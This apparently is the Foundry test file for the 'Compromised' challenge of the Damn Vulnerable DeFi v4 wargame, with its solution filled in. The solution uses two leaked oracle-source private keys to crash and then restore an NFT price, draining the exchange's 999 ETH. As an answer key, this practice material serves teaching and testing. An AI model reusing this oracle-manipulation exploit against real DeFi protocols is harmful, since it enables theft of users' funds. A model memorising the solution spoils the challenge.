// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity ^0.8.0;

import {Test, console} from "forge-std/Test.sol";
import {VmSafe} from "forge-std/Vm.sol";

import {TrustfulOracle} from "../../src/compromised/TrustfulOracle.sol";
import {TrustfulOracleInitializer} from "../../src/compromised/TrustfulOracleInitializer.sol";
import {Exchange} from "../../src/compromised/Exchange.sol";
import {DamnValuableNFT} from "../../src/DamnValuableNFT.sol";

contract CompromisedChallenge is Test {
    address deployer = makeAddr("deployer");
    address player = makeAddr("player");
    address recovery = makeAddr("recovery");

    uint256 constant EXCHANGE_INITIAL_ETH_BALANCE = 999 ether;
    uint256 constant INITIAL_NFT_PRICE = 999 ether;
    uint256 constant PLAYER_INITIAL_ETH_BALANCE = 0.1 ether;
    uint256 constant TRUSTED_SOURCE_INITIAL_ETH_BALANCE = 2 ether;

    address[] sources = [
        0x188Ea627E3531Db590e6f1D71ED83628d1933088,
        0xA417D473c40a4d42BAd35f147c21eEa7973539D8,
        0xab3600bF153A316dE44827e2473056d56B774a40
    ];
    string[] symbols = ["DVNFT", "DVNFT", "DVNFT"];
    uint256[] prices = [INITIAL_NFT_PRICE, INITIAL_NFT_PRICE, INITIAL_NFT_PRICE];

    TrustfulOracle oracle;
    Exchange exchange;
    DamnValuableNFT nft;

    modifier checkSolved() {
        _;
        _isSolved();
    }

    function setUp() public {
        startHoax(deployer);

        for (uint256 i = 0; i < sources.length; i++) {
            vm.deal(sources[i], TRUSTED_SOURCE_INITIAL_ETH_BALANCE);
        }

        vm.deal(player, PLAYER_INITIAL_ETH_BALANCE);

        oracle = (new TrustfulOracleInitializer(sources, symbols, prices)).oracle();

        exchange = new Exchange{value: EXCHANGE_INITIAL_ETH_BALANCE}(address(oracle));
        nft = exchange.token();

        vm.stopPrank();
    }

    function test_assertInitialState() public view {
        for (uint256 i = 0; i < sources.length; i++) {
            assertEq(sources[i].balance, TRUSTED_SOURCE_INITIAL_ETH_BALANCE);
        }
        assertEq(player.balance, PLAYER_INITIAL_ETH_BALANCE);
        assertEq(nft.owner(), address(0));
        assertEq(nft.rolesOf(address(exchange)), nft.MINTER_ROLE());
    }

    function test_compromised() public checkSolved {
        uint256 privateKey1 = 0x7d15bba26c523683bfc3dc7cdc5d1b8a2744447597cf4da1705cf6c993063744;
        uint256 privateKey2 = 0x68bd020ad186b647a691c6a5c0c1529f21ecd09dcc45241402ac60ba377c4159;
        address source1 = vm.addr(privateKey1);
        address source2 = vm.addr(privateKey2);

        require(source1 == sources[0], "source1 mismatch");
        require(source2 == sources[1], "source2 mismatch");

        vm.prank(source1);
        oracle.postPrice("DVNFT", 0);
        vm.prank(source2);
        oracle.postPrice("DVNFT", 0);

        vm.prank(player);
        uint256 id = exchange.buyOne{value: 1 wei}();

        vm.prank(source1);
        oracle.postPrice("DVNFT", INITIAL_NFT_PRICE);
        vm.prank(source2);
        oracle.postPrice("DVNFT", INITIAL_NFT_PRICE);

        vm.startPrank(player);
        nft.approve(address(exchange), id);
        exchange.sellOne(id);
        payable(recovery).transfer(EXCHANGE_INITIAL_ETH_BALANCE);
        vm.stopPrank();
    }

    function _isSolved() private view {
        assertEq(address(exchange).balance, 0);
        assertEq(recovery.balance, EXCHANGE_INITIAL_ETH_BALANCE);
        assertEq(nft.balanceOf(player), 0);
        assertEq(oracle.getMedianPrice("DVNFT"), INITIAL_NFT_PRICE);
    }
}
